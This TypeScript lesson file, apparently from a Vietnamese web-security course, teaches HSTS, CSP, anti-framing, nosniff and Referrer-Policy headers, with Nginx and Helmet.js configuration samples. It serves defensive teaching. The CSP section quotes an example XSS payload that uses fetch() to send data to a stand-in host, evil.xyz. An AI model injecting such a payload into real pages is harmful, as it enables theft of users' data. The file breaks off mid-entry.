import type { Lesson } from '../../types';

export const m10_04_sec_headers: Lesson = {
  slug: 'm10-04-sec-headers',
  module: 10,
  order: 4,
  code: '10.4',
  title: 'Security Headers thiết yếu',
  subtitle: 'Trang bị 5 lá chắn HTTP Response Header miễn phí nhưng cực mạnh cho mọi website: HSTS, frame-ancestors / X-Frame-Options (chống Clickjacking), Content-Security-Policy (CSP), nosniff và Referrer-Policy.',
  minutes: 20,
  level: 'beginner',
  simulator: 'security-headers',
  practicalGoal: {
    goal: 'Tự tay cấu hình, kiểm tra và triển khai an toàn bộ 5 HTTP Security Headers chuẩn hạng A+ trên Nginx/Express/Cloudflare mà không làm vỡ giao diện hay khóa chết subdomain đang chạy Production.',
    applications: [
      {
        situation: 'Vượt qua kiểm thử bảo mật (Pentest) trước ngày ra mắt ứng dụng ngân hàng, ví điện tử hoặc sàn thương mại điện tử',
        howYouUseIt: 'Gắn đủ HSTS, CSP, `frame-ancestors`, `nosniff`, `Referrer-Policy` ngay tại Reverse Proxy để bịt sạch nhóm lỗ hổng "Missing Security Headers" và "Clickjacking" ngay từ vòng quét đầu tiên.',
      },
      {
        situation: 'Khách hàng bấm vào quảng cáo ngoài trang web và báo bị rò rỉ link chứa mã giảm giá hoặc link đặt lại mật khẩu',
        howYouUseIt: 'Đặt `Referrer-Policy: strict-origin-when-cross-origin` để trình duyệt chỉ gửi tên miền gốc, tuyệt đối che giấu toàn bộ đường dẫn và `?token=...` khi đi sang domain khác.',
      },
      {
        situation: 'Cần bật Content-Security-Policy (CSP) cho website đang nhúng VNPay, Google Fonts, Google Analytics mà sợ chặn nhầm làm hỏng nút thanh toán',
        howYouUseIt: 'Chạy chế độ `Content-Security-Policy-Report-Only` trong 1–2 tuần để thu thập báo cáo vi phạm thật từ trình duyệt người dùng, hoàn thiện danh sách trắng rồi mới bật chế độ chặn thật.',
      },
    ],
    usedBy: ['Backend Developer', 'Frontend Developer', 'DevOps / SRE', 'Security / Pentest Engineer'],
  },
  outcomes: [
    'Hiểu cơ chế hoạt động từ bản chất của 5 HTTP Security Headers thiết yếu: HSTS, `frame-ancestors`/`X-Frame-Options`, CSP, `X-Content-Type-Options: nosniff` và `Referrer-Policy`',
    'Giải thích chính xác cách kẻ xấu thực hiện tấn công **Clickjacking**, **SSL Stripping** và **MIME Sniffing**, cùng cách trình duyệt chặn đứng từng loại nhờ Response Header',
    'Biết lộ trình triển khai an toàn trong thực tế Production: nâng dần `max-age` cho HSTS và dùng `Content-Security-Policy-Report-Only` trước khi khóa CSP thật',
    'Tự viết cấu hình Security Headers chuẩn cho Nginx / Helmet.js (Express) và tự kiểm chứng mọi website thật bằng `curl.exe -sI` trên Windows PowerShell',
  ],
  nodes: [
    { id: 'browser', kind: 'browser', label: 'Trình duyệt người dùng', sublabel: 'Thực thi 5 lá chắn bảo vệ', x: 150, y: 215 },
    { id: 'attacker', kind: 'attacker', label: 'Kẻ tấn công', sublabel: 'Clickjacking / Wi-Fi MITM / XSS', x: 500, y: 100 },
    { id: 'edge', kind: 'cdn', label: 'Nginx / CDN / Helmet', sublabel: 'Gắn 5 Security Headers', x: 500, y: 330 },
    { id: 'app', kind: 'server', label: 'Web Application', sublabel: 'Trang HTML & API JSON', x: 840, y: 330 },
    { id: 'report', kind: 'server', label: 'CSP Report Collector', sublabel: 'Thu thập log vi phạm', x: 840, y: 100 },
  ],
  edges: [
    { from: 'browser', to: 'edge', label: 'HTTPS Request / Response' },
    { from: 'edge', to: 'app', label: 'Proxy nội bộ' },
    { from: 'attacker', to: 'browser', label: 'Nhúng iframe / Hạ cấp HTTP / Chèn JS', dashed: true },
    { from: 'browser', to: 'report', label: 'POST /csp-report (JSON)', dashed: true },
  ],
  steps: [
    {
      title: 'Vấn đề: Trình duyệt có sẵn 5 bộ giáp tối tân, nhưng mặc định đều đang TẮT!',
      shortTitle: 'Giáp bị tắt',
      phase: 'problem',
      body: 'Chrome, Safari, Firefox đều tích hợp sẵn những cơ chế phòng thủ cực kỳ mạnh mẽ ngay bên trong trình duyệt. Nhưng để không làm hỏng hàng triệu trang web cũ viết từ thập niên 2000, trình duyệt **mặc định nới lỏng** cho tới khi Server gửi các **HTTP Security Headers** xuống để ra lệnh kích hoạt.',
      callouts: [
        {
          kind: 'key',
          title: 'Bản chất cốt lõi',
          text: 'Security Headers không phải phần mềm phải mua thêm — chúng chỉ là vài dòng chữ ngắn trong HTTP Response Header hướng dẫn trình duyệt của khách hàng tự bảo vệ chính mình!',
        },
      ],
      visibleNodes: ['browser', 'attacker', 'edge', 'app'],
      highlight: ['browser', 'edge'],
      packets: [
        { from: 'edge', to: 'browser', type: 'response', label: '200 OK (Chỉ có Content-Type, 0 Security Headers!)' },
      ],
      metrics: { 'Điểm SecurityHeaders': 'F (Không phòng thủ)', 'Chi phí bổ sung': '0 đồng • 0ms độ trễ' },
    },
    {
      title: 'Hậu quả khi thiếu giáp: Bị hạ cấp HTTP, Clickjacking và rò rỉ dữ liệu ngầm!',
      shortTitle: '3 lỗ hổng mở',
      phase: 'problem',
      body: 'Khi Server trả về trang HTML trống trơn Security Headers, kẻ tấn công có thể khai thác ngay 3 hướng: (1) Đứng ở Wi-Fi quán cà phê chặn gói `http://` đầu tiên để hạ cấp kết nối (SSL Stripping), (2) Nhúng trang chuyển tiền của bạn vào `<iframe>` trong suốt để lừa bấm nhầm, (3) Đọc trộm URL bí mật qua header `Referer`.',
      visibleNodes: ['browser', 'attacker', 'edge', 'app'],
      highlight: ['attacker', 'browser'],
      packets: [
        { from: 'attacker', to: 'browser', type: 'error', label: 'Nhúng web vào iframe opacity: 0!' },
        { from: 'attacker', to: 'browser', type: 'error', label: 'Chặn http:// trước khi kịp redirect HTTPS!' },
      ],
      metrics: { 'Rủi ro chính': 'MITM • Clickjacking • XSS', 'Bị Pentest đánh rớt?': 'Chắc chắn 100%' },
    },
    {
      title: 'Nơi đặt lý tưởng: Gắn tập trung tại tầng Nginx / CDN / Middleware',
      shortTitle: 'Đặt tại Edge',
      phase: 'setup',
      body: 'Thay vì để từng lập trình viên tự nhớ gắn header trong 50 API và 200 trang HTML riêng lẻ, đội ngũ chuyên nghiệp gắn bộ Security Headers tập trung ngay tại **Reverse Proxy (Nginx, Cloudflare)** hoặc middleware đầu cổng (như **Helmet.js** trong Express). Mọi response đi ra đều tự động mặc đủ giáp!',
      visibleNodes: ['browser', 'edge', 'app'],
      highlight: ['edge'],
      packets: [
        { from: 'app', to: 'edge', type: 'response', label: 'HTML / JSON từ App' },
        { from: 'edge', to: 'browser', type: 'response', label: 'Tự động kẹp đủ 5 Security Headers!' },
      ],
      metrics: { 'Kiến trúc': 'Defense-in-Depth tại Edge', 'Lỗi hay gặp': 'Quên từ khóa always trên Nginx' },
    },
    {
      title: 'Lá chắn 1 — HSTS: Ép trình duyệt CHỈ ĐƯỢC nói chuyện qua HTTPS!',
      shortTitle: '1. HSTS',
      phase: 'solution',
      body: 'Khi nhận `Strict-Transport-Security: max-age=31536000; includeSubDomains`, trình duyệt ghi nhớ suốt 1 năm: dù người dùng gõ tay `http://bank.vn` hay bấm link `http://`, trình duyệt **tự đổi sang `https://` ngay trong nội bộ máy** trước khi 1 byte nào kịp bay ra mạng Wi-Fi công cộng!',
      callouts: [
        {
          kind: 'myth',
          title: 'Có Redirect 301 sang HTTPS rồi, cần gì HSTS?',
          text: 'Redirect 301 vẫn gửi 1 gói `http://` không mã hóa đi trước! Hacker ở Wi-Fi công cộng chặn đúng gói đầu tiên đó (SSL Stripping) để ngồi giữa nghe lén. HSTS triệt tiêu hoàn toàn gói `http://` đầu tiên đó!',
        },
      ],
      visibleNodes: ['browser', 'attacker', 'edge'],
      highlight: ['browser', 'edge'],
      packets: [
        { from: 'edge', to: 'browser', type: 'response', label: 'Strict-Transport-Security: max-age=31536000' },
        { from: 'attacker', to: 'browser', type: 'lost', label: 'SSL Stripping thất bại — trình duyệt từ chối HTTP!' },
      ],
      metrics: { 'Chống tấn công': 'SSL Stripping / Downgrade', 'Cấp cao nhất': 'HSTS Preload List' },
    },
    {
      title: 'Lá chắn 2 — `frame-ancestors` & `X-Frame-Options`: Khóa chặt Clickjacking!',
      shortTitle: '2. Chống Frame',
      phase: 'solution',
      body: 'Trong tấn công **Clickjacking**, kẻ xấu tạo trang "Bấm nhận iPhone miễn phí", rồi đặt một `<iframe>` chứa trang ngân hàng của bạn đè lên đúng nút đó với độ trong suốt `opacity: 0`. Nạn nhân tưởng bấm nhận quà, hóa ra đang bấm nút **"Xác nhận chuyển khoản"**! Đặt `CSP: frame-ancestors \'none\'` kèm `X-Frame-Options: DENY` sẽ khiến trình duyệt từ chối hiển thị trang bạn trong mọi iframe lạ.',
      visibleNodes: ['browser', 'attacker', 'edge'],
      highlight: ['browser', 'edge'],
      packets: [
        { from: 'edge', to: 'browser', type: 'response', label: "CSP: frame-ancestors 'none' + X-Frame-Options: DENY" },
        { from: 'attacker', to: 'browser', type: 'lost', label: 'Trình duyệt chặn hiển thị iframe tàng hình!' },
      ],
      metrics: { 'Chuẩn hiện đại': 'CSP frame-ancestors', 'Tương thích cũ': 'X-Frame-Options: DENY' },
    },
    {
      title: 'Lá chắn 3 — `Content-Security-Policy` (CSP): Danh sách trắng mọi tài nguyên',
      shortTitle: '3. CSP chặt',
      phase: 'solution',
      body: '**CSP** là lá chắn mạnh nhất chống XSS và trộm dữ liệu (Data Exfiltration): Server liệt kê chính xác tên miền nào được phép tải JS (`script-src`), CSS (`style-src`), Ảnh (`img-src`), hay gọi API (`connect-src`). Dù trang có bị lọt lỗ hổng XSS chèn `<script>fetch("https://evil.xyz/steal")</script>`, trình duyệt thấy thiếu `nonce` hợp lệ hoặc sai tên miền liền **khóa cứng không cho chạy**!',
      callouts: [
        {
          kind: 'good',
          title: 'Quy tắc vàng khi bật CSP',
          text: 'KHÔNG BAO GIỜ bật thẳng CSP chặt lên Production ngay ngày đầu! Luôn chạy `Content-Security-Policy-Report-Only` kèm endpoint báo cáo để kiểm tra hết script thanh toán/analytics trước đã.',
        },
      ],
      visibleNodes: ['browser', 'attacker', 'edge', 'report'],
      highlight: ['browser', 'report'],
      packets: [
        { from: 'edge', to: 'browser', type: 'response', label: "CSP: default-src 'self'; script-src 'self' 'nonce-r8a'" },
        { from: 'attacker', to: 'browser', type: 'lost', label: 'Script XSS lạ không có nonce → Bị chặn!' },
        { from: 'browser', to: 'report', type: 'event', label: 'POST /csp-report (Báo ngay cho đội Security!)' },
      ],
      metrics: { 'Chặn XSS & Magecart': 'Có (Nonce / Hash)', 'Thử nghiệm an toàn': 'CSP-Report-Only' },
    },
    {
      title: 'Lá chắn 4 — `X-Content-Type-Options: nosniff`: Cấm trình duyệt tự đoán định dạng!',
      shortTitle: '4. nosniff',
      phase: 'solution',
      body: 'Nếu người dùng upload một file đặt tên `avatar.jpg`, nhưng bên trong lại lén nhét mã `<script>alert(1)</script>`, trình duyệt cũ có thói quen "nhanh nhảu" đọc vài byte đầu (**MIME Sniffing**), thấy giống HTML/JS liền đem ra chạy như code! Header `X-Content-Type-Options: nosniff` bắt buộc trình duyệt tin tuyệt đối vào `Content-Type` do Server khai báo: đã ghi là `image/jpeg` thì chỉ vẽ ảnh, cấm chạy script!',
      visibleNodes: ['browser', 'edge', 'app'],
      highlight: ['browser', 'edge'],
      packets: [
        { from: 'edge', to: 'browser', type: 'response', label: 'Content-Type: image/jpeg + X-Content-Type-Options: nosniff' },
      ],
      metrics: { 'Chống tấn công': 'MIME Confusion / Polyglot XSS', 'Cấu hình': '1 dòng duy nhất, 0% rủi ro' },
    },
    {
      title: 'Lá chắn 5 — `Referrer-Policy` & `Permissions-Policy`: Giữ kín URL & phần cứng',
      shortTitle: '5. Ref & Perm',
      phase: 'solution',
      body: 'Mặc định khi người dùng ở trang `https://shop.vn/reset-password?token=9f8a7b` bấm sang 1 link báo bên ngoài, trình duyệt gửi kèm header `Referer` tiết lộ URL cũ. Đặt `Referrer-Policy: strict-origin-when-cross-origin` khiến trình duyệt chỉ gửi mỗi `https://shop.vn/` (giấu sạch path và `?token=...`). Kết hợp `Permissions-Policy: camera=(), microphone=(), geolocation=()` để khóa quyền phần cứng không dùng.',
      callouts: [
        {
          kind: 'changed',
          title: 'Phân biệt Same-Origin vs Cross-Origin',
          text: 'Với `strict-origin-when-cross-origin`, đi lại nội bộ trong `shop.vn` vẫn gửi đủ URL để Analytics hoạt động bình thường; chỉ khi nhảy ra trang ngoài (hoặc từ HTTPS xuống HTTP) mới cắt sạch path bí mật!',
        },
      ],
      visibleNodes: ['browser', 'edge', 'app'],
      highlight: ['browser', 'edge'],
      packets: [
        { from: 'edge', to: 'browser', type: 'response', label: 'Referrer-Policy: strict-origin-when-cross-origin' },
      ],
      metrics: { 'Chống lộ Token URL': 'Referrer-Policy', 'Khóa Camera/GPS': 'Permissions-Policy' },
    },
    {
      title: 'Tóm tắt: 5 dòng cấu hình miễn phí nâng website từ hạng F lên hạng A+!',
      shortTitle: 'Tóm tắt A+',
      phase: 'recap',
      body: 'Chỉ với 5 dòng header đặt tại Nginx/CDN hoặc Helmet.js (HSTS, `frame-ancestors`/XFO, CSP, `nosniff`, `Referrer-Policy`), bạn kích hoạt toàn bộ hệ thống phòng thủ nhiều lớp của trình duyệt cho hàng triệu người dùng mà không tốn thêm CPU hay độ trễ mạng.',
      visibleNodes: ['browser', 'edge', 'app', 'report'],
      highlight: ['edge', 'browser'],
      packets: [
        { from: 'edge', to: 'browser', type: 'response', label: 'Bộ 5 Security Headers chuẩn → Điểm A+!' },
      ],
      metrics: { 'Kiểm tra nhanh': 'curl.exe -sI + securityheaders.com', 'Độ trễ cộng thêm': '≈ 0ms' },
    },
  ],
  theory: {
    intro:
      'Trình duyệt hiện đại thực chất là một pháo đài an ninh khổng lồ với nhiều lớp cách ly cực mạnh. Tuy nhiên, để giữ tương thích ngược với hàng triệu trang web cũ, hầu hết lớp giáp bảo vệ cao cấp đều chỉ được bật khi máy chủ chủ động gửi lệnh xuống thông qua **HTTP Security Headers**. Hiểu rõ từng header và lộ trình triển khai an toàn là kỹ năng bắt buộc của mọi kỹ sư web.',
    beginnerAnalogy: {
      headline: '5 Security Headers giống như "5 bảng nội quy dán ngay cửa ra vào" mà bác bảo vệ (Trình duyệt) bắt buộc mọi người tuân theo!',
      story:
        '- **HSTS:** *"Chỉ được đi vào ngân hàng qua cửa bọc thép có khóa mật mã (HTTPS), khóa vĩnh viễn cửa phụ không khóa (HTTP) dù khách có quen đi đường cũ!"*\n- **`frame-ancestors` / `X-Frame-Options`:** *"Cấm mọi rạp chiếu phim bên ngoài chiếu hình phòng giao dịch này lên tấm kính trong suốt để lừa khách bấm nhầm nút chuyển tiền!"*\n- **CSP:** *"Chỉ những nhân viên đeo thẻ phát trong ngày (`nonce`) hoặc đến từ đúng danh sách đối tác duyệt trước mới được phép phát biểu — kẻ lạ mặt lẻn vào bị bịt miệng lập tức!"*\n- **`nosniff`:** *"Hộp nào ghi nhãn là Bưu ảnh thì chỉ được ngắm bằng mắt, tuyệt đối không được tự ý mở ra chạy như đĩa chương trình!"*\n- **`Referrer-Policy`:** *"Khi bước ra khỏi ngân hàng sang tiệm cà phê đối diện, chỉ được nói mình vừa từ ngân hàng ra — tuyệt đối không được đọc to số két sắt hay mã rút tiền (`?token=...`)!"*',
      mapping: [
        { realLife: 'Chỉ đi cửa bọc thép HTTPS, khóa hẳn cửa thường', techConcept: '`Strict-Transport-Security` (HSTS)', meaning: 'Ép trình duyệt tự nâng cấp mọi truy cập sang HTTPS ngay trong máy, chặn SSL Stripping.' },
        { realLife: 'Cấm chiếu phòng giao dịch lên tấm kính tàng hình', techConcept: '`CSP: frame-ancestors` & `X-Frame-Options`', meaning: 'Ngăn trang web bị nhúng trong `<iframe>` trên trang lạ (chống Clickjacking).' },
        { realLife: 'Danh sách trắng đối tác & thẻ tên cấp theo lượt', techConcept: '`Content-Security-Policy` (CSP)', meaning: 'Kiểm soát chặt nguồn tải JS, CSS, ảnh, API để triệt tiêu XSS và đánh cắp dữ liệu ngầm.' },
        { realLife: 'Tin đúng nhãn hộp, không tự đoán ảnh thành chương trình', techConcept: '`X-Content-Type-Options: nosniff`', meaning: 'Cấm trình duyệt MIME Sniffing, ngăn file upload giả dạng ảnh bị thực thi thành JavaScript.' },
        { realLife: 'Bước ra khỏi tòa nhà thì giấu số phòng bí mật', techConcept: '`Referrer-Policy: strict-origin-when-cross-origin`', meaning: 'Chỉ gửi tên miền gốc khi đi sang trang ngoài, che kín path và tham số nhạy cảm.' },
      ],
    },
    sections: [
      {
        heading: '1. Bảng đối chiếu 6 HTTP Security Headers chuẩn OWASP Production',
        paragraphs: [
          'Dưới đây là bộ 5 lá chắn cốt lõi (cộng thêm `Permissions-Policy` để khóa quyền phần cứng) được OWASP khuyến nghị bật mặc định trên mọi ứng dụng web thương mại. Điểm hay nhất là chúng hoạt động trực tiếp tại tầng trình duyệt mà hầu như không ảnh hưởng hiệu năng server:',
        ],
        table: {
          headers: ['Header', 'Giá trị khuyến nghị', 'Tấn công ngăn chặn được', 'Lưu ý triển khai'],
          rows: [
            ['`Strict-Transport-Security`', '`max-age=31536000; includeSubDomains`', 'Hạ cấp HTTP (SSL Stripping), nghe lén MITM Wi-Fi công cộng', 'Tăng dần `max-age` từ `300` → `86400` → `31536000` sau khi kiểm tra hết subdomain!'],
            ['`Content-Security-Policy`', '`default-src \'self\'; script-src \'self\' \'nonce-...\'; frame-ancestors \'none\'; object-src \'none\'`', 'XSS, Magecart trộm thẻ thanh toán, Clickjacking, Data Exfiltration', 'Chạy `Content-Security-Policy-Report-Only` 1–2 tuần trước khi chuyển sang chặn thật.'],
            ['`X-Frame-Options`', '`DENY` (hoặc `SAMEORIGIN`)', 'Clickjacking (fallback cho trình duyệt rất cũ)', 'Ưu tiên `CSP: frame-ancestors` vì hỗ trợ whitelist nhiều domain cụ thể.'],
            ['`X-Content-Type-Options`', '`nosniff`', 'MIME-Type Sniffing XSS (chạy file upload giả ảnh thành JS)', 'An toàn tuyệt đối, bật ngay lập tức cho cả HTML lẫn API JSON!'],
            ['`Referrer-Policy`', '`strict-origin-when-cross-origin`', 'Lộ path bí mật, `?token=...`, mã đơn hàng qua header `Referer`', 'Cân bằng hoàn hảo giữa bảo mật và vẫn giữ thống kê nguồn truy cập (Analytics).'],
            ['`Permissions-Policy`', '`camera=(), microphone=(), geolocation=()`', 'Script bên thứ 3 hoặc iframe nhúng lén xin quyền Camera/Mic/GPS', 'Chỉ mở lại quyền cho `self` nếu ứng dụng thực sự dùng (ví dụ eKYC cần camera).'],
          ],
        },
      },
      {
        heading: '2. Giải phẫu Content-Security-Policy (CSP): Tại sao `nonce` lại đánh bại XSS?',
        paragraphs: [
          'Nhiều người mới cấu hình CSP bằng cách thêm `\'unsafe-inline\'` vì thấy trang bị lỗi script nội tuyến. Thực tế, thêm `\'unsafe-inline\'` vào `script-src` sẽ làm **mất gần như toàn bộ tác dụng chống XSS của CSP**, bởi kẻ tấn công chỉ cần chèn `<script>...</script>` trực tiếp vào HTML là chạy được ngay!',
          'Thay vào đó, thiết kế chuẩn hiện đại là **Strict CSP dùng Nonce (Number used once)** hoặc **Hash (SHA-256)**: mỗi khi Server render một trang HTML mới, Server sinh một chuỗi ngẫu nhiên mật mã mới toanh (ví dụ `nonce-k9X2pQ7m...`), gắn vào cả HTTP Header lẫn đúng các thẻ `<script nonce="k9X2pQ7m...">` hợp lệ của ứng dụng.',
          'Vì kẻ tấn công XSS không bao giờ đoán trước được chuỗi ngẫu nhiên mới của từng request, mọi thẻ `<script>` do hacker bơm vào đều bị trình duyệt phớt lờ không thực thi!',
        ],
        table: {
          headers: ['Chỉ thị CSP (Directive)', 'Kiểm soát tài nguyên nào?', 'Giá trị an toàn mẫu'],
          rows: [
            ['`default-src`', 'Luật dự phòng cho mọi loại tài nguyên không khai báo riêng', '`\'self\'` (hoặc `\'none\'` cho API JSON)'],
            ['`script-src`', 'Nguồn được phép tải và chạy JavaScript', '`\'self\' \'nonce-a8f3...\' \'strict-dynamic\'`'],
            ['`connect-src`', 'URL được phép gọi bằng `fetch()`, `XHR`, `WebSocket`', '`\'self\' https://api.shop.vn wss://chat.shop.vn`'],
            ['`img-src` / `font-src`', 'Nguồn tải hình ảnh và phông chữ', '`\'self\' https://cdn.shop.vn data:`'],
            ['`frame-ancestors`', 'Những trang nào được phép nhúng web bạn vào `<iframe>`', '`\'none\'` (chống Clickjacking tuyệt đối)'],
            ['`base-uri` & `object-src`', 'Chặn đổi thẻ `<base>` và chặn plugin Flash/Java cũ', '`base-uri \'self\'; object-src \'none\'`'],
          ],
        },
      },
      {
        heading: '3. Lộ trình bật HSTS & HSTS Preload mà không tự "khóa chết" hệ thống',
        paragraphs: [
          'Cơ chế HSTS rất mạnh nhưng cũng là con dao hai lưỡi nếu bật nóng vội. Một khi trình duyệt của người dùng đã lưu chính sách `Strict-Transport-Security: max-age=31536000; includeSubDomains`, trình duyệt sẽ **cấm cứng mọi kết nối HTTP và không cho phép bấm nút "Tiếp tục truy cập không an toàn"** nếu chứng chỉ TLS bị lỗi hoặc một subdomain nội bộ cũ chưa có HTTPS.',
          'Vì vậy, các đội ngũ SRE chuyên nghiệp luôn tuân thủ lộ trình 4 bậc: (1) Bật `max-age=300` (5 phút) KHÔNG có `includeSubDomains` để xác nhận domain chính chạy HTTPS trơn tru; (2) Kiểm kê toàn bộ DNS records của công ty để đảm bảo 100% subdomain (kể cả `erp.`, `legacy.`, `staging.`) đều có chứng chỉ TLS hợp lệ; (3) Nâng dần `max-age=86400` (1 ngày) → `2592000` (30 ngày) → `31536000` (1 năm) kèm `includeSubDomains`; (4) Cuối cùng mới cân nhắc thêm cờ `preload` và gửi đăng ký lên `hstspreload.org` để bảo vệ cả **lần truy cập đầu tiên trong đời** (giải quyết bài toán TOFU — Trust On First Use).',
        ],
      },
      {
        heading: '4. Mẫu cấu hình Production thực chiến: Nginx & Node.js (Helmet.js)',
        paragraphs: [
          'Trong hệ thống thực tế, bạn nên cấu hình Security Headers tập trung bằng một file snippet trên Nginx (nhớ luôn có từ khóa **`always`** để header vẫn xuất hiện trên cả trang lỗi `400`/`404`/`500`), hoặc dùng thư viện chuẩn `helmet` ngay đầu chuỗi middleware của Express/Fastify:',
        ],
        code: {
          language: 'nginx',
          caption: 'File /etc/nginx/snippets/security-headers.conf + cấu hình Helmet.js tương đương cho Express',
          content: `# ===== 1. NGINX (/etc/nginx/snippets/security-headers.conf) =====
# Luôn có từ khóa "always" để áp dụng cho cả mã lỗi 4xx / 5xx!
add_header Strict-Transport-Security "max-age=31536000; includeSubDomains" always;
add_header Content-Security-Policy "default-src 'self'; script-src 'self' https://cdn.shop.vn; style-src 'self' https://fonts.googleapis.com; font-src 'self' https://fonts.gstatic.com; img-src 'self' https://cdn.shop.vn data:; connect-src 'self' https://api.shop.vn; frame-ancestors 'none'; object-src 'none'; base-uri 'self'" always;
add_header X-Frame-Options "DENY" always;
add_header X-Content-Type-Options "nosniff" always;
add_header Referrer-Policy "strict-origin-when-cross-origin" always;
add_header Permissions-Policy "camera=(), microphone=(), geolocation=()" always;

# ===== 2. EXPRESS / NODE.JS (Helmet.js + CSP Nonce theo từng request) =====
# app.use((req, res, next) => {
#   res.locals.cspNonce = crypto.randomBytes(16).toString("base64");
#   next();
# });
# app.use(helmet({
#   hsts: { maxAge: 31536000, includeSubDomains: true },
#   referrerPolicy: { policy: "strict-origin-when-cross-origin" },
#   contentSecurityPolicy: {
#     reportOnly: true, // Giai đoạn 1: chỉ thu báo cáo, chưa chặn thật!
#     directives: {
#       defaultSrc: ["'self'"],
#       scriptSrc: ["'self'", (req, res) => "'nonce-" + res.locals.cspNonce + "'"],
#       frameAncestors: ["'none'"],
#       reportUri: "/api/csp-report"
#     }
#   }
# }));`,
        },
      },
      {
        heading: '5. Bảo vệ cả API thuần JSON & Tích hợp tự động vào CI/CD',
        paragraphs: [
          'Nhiều lập trình viên tưởng rằng các máy chủ chỉ trả về API JSON (`api.shop.vn`) thì không cần Security Headers. Thực tế, kẻ tấn công vẫn có thể dẫn trình duyệt nạn nhân mở trực tiếp URL API JSON nếu API đó thiếu `X-Content-Type-Options: nosniff` (trình duyệt có thể đoán nhầm lỗi phản hồi thành HTML) hoặc thiếu HSTS khiến token bị hạ cấp gửi qua HTTP.',
          'Với API thuần JSON, bộ header tối giản nhưng cực chặt nên đặt mặc định là: `Strict-Transport-Security`, `X-Content-Type-Options: nosniff`, `Content-Security-Policy: default-src \'none\'; frame-ancestors \'none\'`, và `Cache-Control: no-store` cho dữ liệu cá nhân. Hãy thêm một bước kiểm tra tự động trong CI/CD (dùng `curl.exe -sI` hoặc test tự động) để cảnh báo ngay nếu ai đó vô tình xóa mất Security Header khi sửa cấu hình Nginx!',
        ],
      },
    ],
    edgeCases: [
      {
        title: 'Bật `HSTS` kèm `includeSubDomains` quá sớm làm "chết đứng" subdomain nội bộ chưa có HTTPS',
        scenario: 'Admin bật ngay `Strict-Transport-Security: max-age=31536000; includeSubDomains` cho `company.vn`, quên mất rằng hệ thống kế toán cũ `legacy-erp.company.vn` chỉ chạy `http://`.',
        impact: 'Trình duyệt của mọi nhân viên từng vào `company.vn` lập tức KHÓA CỨNG `legacy-erp.company.vn` sang HTTPS suốt 1 năm — hoàn toàn không có nút bỏ qua cảnh báo để truy cập!',
        mitigation: 'Kiểm kê sạch mọi subdomain trong DNS, bật HSTS theo bậc `max-age=300` trước, xác nhận 100% subdomain hỗ trợ HTTPS rồi mới bật `includeSubDomains` và nâng lên `31536000`.',
      },
      {
        title: 'Bẫy kế thừa `add_header` kinh điển của Nginx làm bay sạch Security Headers ở 1 route!',
        scenario: 'File cấu hình Nginx đặt đủ 5 dòng `add_header` ở khối `server {}`. Sau đó một dev thêm đúng 1 dòng `add_header Cache-Control "public, max-age=3600";` bên trong khối `location /assets/ {}`.',
        impact: 'Theo cơ chế của Nginx, chỉ cần một khối `location` con có BẤT KỲ lệnh `add_header` nào, nó sẽ **XÓA SẠCH kế thừa** toàn bộ `add_header` của khối `server` cha — trang đó bỗng mất trắng HSTS, CSP và `nosniff`!',
        mitigation: 'Tách 5 Security Headers vào file riêng `/etc/nginx/snippets/security-headers.conf` và `include` lại trong mọi khối `location` có khai báo `add_header` riêng, kết hợp kiểm tra tự động trong CI/CD.',
      },
      {
        title: 'Triển khai CSP quá chặt ngay ngày đầu làm gãy nút thanh toán VNPay / Google Fonts',
        scenario: 'Bật thẳng `Content-Security-Policy: default-src \'self\'` lên Production mà không kiểm thử trước với các script bên thứ 3.',
        impact: 'Trình duyệt chặn đứng SDK thanh toán, Google Fonts, bản đồ và nút chat CSKH — tỷ lệ chuyển đổi đơn hàng rơi thẳng về 0%!',
        mitigation: 'Luôn chạy **`Content-Security-Policy-Report-Only`** kèm `report-to` / `report-uri` trong 1–2 tuần, gom sạch mọi domain hợp lệ và nonce cần thiết rồi mới bật CSP thực thi.',
      },
      {
        title: 'Chứng chỉ TLS hết hạn trên tên miền đã bật HSTS khiến khách hàng không thể cứu vãn',
        scenario: 'Website ngân hàng đã bật HSTS 1 năm nhưng quên tự động gia hạn chứng chỉ TLS vào nửa đêm.',
        impact: 'Khác với trang thường (khách còn bấm "Nâng cao → Tiếp tục truy cập" được), với HSTS trình duyệt **khóa chết nút bỏ qua** để chống MITM — toàn bộ khách hàng bị chặn cứng cho đến khi thay chứng chỉ mới!',
        mitigation: 'Tự động hóa gia hạn chứng chỉ (Certbot / ACME / Cloudflare) và đặt cảnh báo SRE trước hạn ít nhất 30 ngày và 14 ngày.',
      },
    ],
    juniorVsSenior: [
      {
        topic: 'Cấu hình `add_header` trên Nginx',
        junior: 'Viết `add_header X-Content-Type-Options "nosniff";` thiếu `always` và không để ý khối `location` con ghi đè mất toàn bộ header của khối `server`.',
        senior: 'Luôn thêm từ khóa **`always`**, quản lý tập trung bằng file snippet `include security-headers.conf;`, và chạy kiểm tra tự động bằng script trên mọi endpoint quan trọng sau mỗi lần deploy.',
      },
      {
        topic: 'Triển khai Content-Security-Policy (CSP)',
        junior: 'Thấy giao diện lỗi liền thêm `\'unsafe-inline\'`, `\'unsafe-eval\'` và `*` cho nhanh xong việc — vô tình biến CSP thành tờ giấy trắng vô tác dụng.',
        senior: 'Dùng **`CSP-Report-Only`** thu log vi phạm từ traffic thật, cấu hình Strict CSP dựa trên **`nonce` ngẫu nhiên theo từng request** hoặc hash SHA-256, loại bỏ hoàn toàn `unsafe-inline`.',
      },
      {
        topic: 'Chống Clickjacking khi cần nhúng widget cho đối tác',
        junior: 'Gỡ bỏ hoàn toàn `X-Frame-Options: DENY` cho cả website chỉ vì 1 trang thanh toán cần đối tác nhúng vào iframe.',
        senior: 'Giữ nguyên `frame-ancestors \'none\'` cho toàn bộ website, và chỉ mở ngoại lệ duy nhất cho route `/checkout-widget` bằng **`Content-Security-Policy: frame-ancestors https://partner.vn`**.',
      },
      {
        topic: 'Bảo vệ API JSON (`api.domain.vn`)',
        junior: 'Nghĩ API chỉ trả JSON không hiển thị trình duyệt nên không gắn bất kỳ Security Header nào.',
        senior: 'Vẫn gắn đủ `HSTS`, `X-Content-Type-Options: nosniff`, `CSP: default-src \'none\'; frame-ancestors \'none\'` và `Cache-Control: no-store` để phòng thủ nhiều lớp.',
      },
    ],
    myths: [
      {
        myth: 'Header `X-XSS-Protection: 1; mode=block` là bắt buộc phải bật để chống XSS.',
